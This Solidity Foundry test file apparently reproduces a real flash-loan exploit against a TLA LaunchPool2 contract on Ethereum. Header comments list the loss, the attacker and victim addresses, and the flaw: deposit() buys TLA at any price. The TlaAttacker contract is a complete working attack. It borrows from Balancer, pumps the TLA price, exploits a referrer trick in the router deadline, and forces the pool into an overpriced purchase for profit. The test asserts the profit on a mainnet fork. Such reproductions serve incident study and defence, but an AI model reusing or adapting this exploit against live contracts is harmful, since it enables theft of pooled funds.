// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~1.56K USD (the pool paid 0.9824 WETH for TLA that could be sold for 0.0288 WETH); attacker profit 0.185284 WETH + 1 USDC
// Attacker : https://etherscan.io/address/0x288d07e8f1ae3af002b8addaff9c6ed186f233ed
// Attack Contract : https://etherscan.io/address/0xbadd6ee723812a03b87bc6517108bdfa40e76db0
// Vulnerable Contract : https://etherscan.io/address/0x82bcfb5695a7e5c3ce2a9f49bfaf6e28bb23f486 (LaunchPool2 proxy)
// Attack Tx : https://etherscan.io/tx/0xe373f44c4d975e7aaec7b97e4281c9029276b61fdc37e09f3ca6a44f8952754d
//
// @Info
// Implementation : https://etherscan.io/address/0x3fcef799a0fe48fc670ad17d67b9cd8ee31dbef8#code
// TLA token : https://etherscan.io/address/0x080f0a3d6c0d074e40397f352a9e57ad5110a6a9
// TLA/WETH pair : https://etherscan.io/address/0x96e0fd56729a859ab2c4dec71d2d6a0e06685e93
//
// deposit() first spends the pool's own WETH on TLA with a minimum output of 0, at whatever price the pair shows.
// The attacker raises that price, shapes the two inputs of the purchase size (the pool's qTLA balance and its total
// value locked) until the size fits under the pair's TLA reserve, then calls deposit(WETH, 0).
// Flash loan: Balancer Vault, 20,000 USDC and 1.5 WETH. The amounts are those of the attack transaction.

interface ITlaERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external;
    function transfer(address, uint256) external;
}

interface ITlaRouter {
    function getAmountsIn(uint256, address[] calldata) external view returns (uint256[] memory);
    function getAmountsOut(uint256, address[] calldata) external view returns (uint256[] memory);
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256) external returns (uint256[] memory);
    function swapTokensForExactTokens(uint256, uint256, address[] calldata, address, uint256) external returns (uint256[] memory);
    function claimA(address, address, address) external;
}

interface ITlaPool {
    function deposit(address, uint256) external;
    function withdraw(address, uint256) external;
}

interface ITlaVault {
    function flashLoan(address, address[] calldata, uint256[] calldata, bytes calldata) external;
}

address constant TLA_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant TLA_USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant TLA = 0x080f0A3d6c0D074e40397F352A9e57Ad5110a6a9;
address constant QTLA = 0x58a753F21f858fdC8Aa67a13bDBe3Abb2161B904;
address constant TLA_ROUTER = 0x72e5B0cb1099E664e044A7fD4185d3aF8965E095;
address constant TLA_POOL = 0x82Bcfb5695a7E5c3cE2a9f49bFAf6e28BB23F486;
address constant TLA_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant TLA_UNIV2 = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;

contract TlaAttacker {
    uint256 constant USDC_DEPOSIT = 15_658_674_847;

    function start() external {
        address[] memory tokens = new address[](2);
        tokens[0] = TLA_USDC;
        tokens[1] = TLA_WETH;
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 20_000e6;
        amounts[1] = 1.5 ether;
        ITlaVault(TLA_VAULT).flashLoan(address(this), tokens, amounts, "");
        ITlaERC20(TLA_WETH).transfer(msg.sender, ITlaERC20(TLA_WETH).balanceOf(address(this)));
        ITlaERC20(TLA_USDC).transfer(msg.sender, ITlaERC20(TLA_USDC).balanceOf(address(this)));
    }

    function _path(address a, address b) internal pure returns (address[] memory p) {
        p = new address[](2);
        p[0] = a;
        p[1] = b;
    }

    function receiveFlashLoan(address[] calldata, uint256[] calldata, uint256[] calldata, bytes calldata) external {
        require(msg.sender == TLA_VAULT);
        ITlaRouter router = ITlaRouter(TLA_ROUTER);
        ITlaERC20(TLA_WETH).approve(TLA_ROUTER, type(uint256).max);
        ITlaERC20(TLA).approve(TLA_ROUTER, type(uint256).max);
        ITlaERC20(QTLA).approve(TLA, type(uint256).max);

        // The router binds the address in the high bits of the deadline as tx.origin's referrer,
        // so part of each swap tax comes back to this contract
        uint256 deadline = uint256(uint160(address(this))) << 96 | block.timestamp;

        // Buy TLA to the pool: the pool's qTLA is spent, the reward quota goes to this contract
        uint256 first = router.getAmountsIn(444_600_000e18, _path(TLA_WETH, TLA))[0];
        router.swapExactTokensForTokens(first, 0, _path(TLA_WETH, TLA), TLA_POOL, deadline);
        router.claimA(address(this), TLA, TLA_WETH);
        // Give part of the qTLA back so the pool can still pay for the forced purchase
        ITlaERC20(QTLA).transfer(TLA_POOL, 111_395_058_072795917134890309);

        uint256 second = router.getAmountsIn(198_015_855_230202022298981013, _path(TLA_WETH, TLA))[0];
        uint256 bought =
            router.swapExactTokensForTokens(second, 0, _path(TLA_WETH, TLA), address(this), deadline)[1];

        ITlaERC20(TLA_USDC).approve(TLA_POOL, type(uint256).max);
        ITlaPool(TLA_POOL).deposit(TLA_USDC, USDC_DEPOSIT);
        ITlaPool(TLA_POOL).deposit(TLA_WETH, 0); // the pool buys with all its WETH

        router.swapExactTokensForTokens(bought, 0, _path(TLA, TLA_WETH), address(this), deadline);
        ITlaPool(TLA_POOL).withdraw(TLA_USDC, USDC_DEPOSIT);

        // Cover the 0.1% withdraw tax (and leave 1 USDC)
        ITlaERC20(TLA_WETH).approve(TLA_UNIV2, type(uint256).max);
        ITlaRouter(TLA_UNIV2).swapTokensForExactTokens(
            14_779_634, 0.05 ether, _path(TLA_WETH, TLA_USDC), address(this), block.timestamp
        );
        ITlaERC20(TLA_USDC).transfer(TLA_VAULT, 20_000e6);
        ITlaERC20(TLA_WETH).transfer(TLA_VAULT, 1.5 ether);
    }
}

contract TLALaunchPool_exp is BaseTestWithBalanceLog {
    function setUp() public {
        vm.createSelectFork("mainnet", 26_749_004);
        vm.roll(26_749_005);
        vm.warp(1_798_704_899);
        fundingToken = TLA_WETH;
    }

    function testExploit() public balanceLog {
        uint256 fair = ITlaRouter(TLA_ROUTER).getAmountsOut(982393313288465067, _path(TLA_WETH, TLA))[1];
        uint256 tlaBefore = ITlaERC20(TLA).balanceOf(TLA_POOL);

        uint256 wethBefore = ITlaERC20(TLA_WETH).balanceOf(address(this));
        uint256 usdcBefore = ITlaERC20(TLA_USDC).balanceOf(address(this));
        TlaAttacker a = new TlaAttacker();
        a.start();

        uint256 received = ITlaERC20(TLA).balanceOf(TLA_POOL) - tlaBefore;
        emit log_named_decimal_uint("TLA for the pool's WETH at the starting price", fair, 18);
        emit log_named_decimal_uint("TLA the pool gained in total", received, 18);
        assertEq(ITlaERC20(TLA_WETH).balanceOf(TLA_POOL), 0);
        assertEq(tlaBefore, 54410081035525105316442206);
        assertEq(received, 556895038639371769987183308);
        assertEq(ITlaERC20(TLA_WETH).balanceOf(address(this)) - wethBefore, 185284496491613710);
        assertEq(ITlaERC20(TLA_USDC).balanceOf(address(this)) - usdcBefore, 1e6);
    }

    function _path(address a, address b) internal pure returns (address[] memory p) {
        p = new address[](2);
        p[0] = a;
        p[1] = b;
    }
}
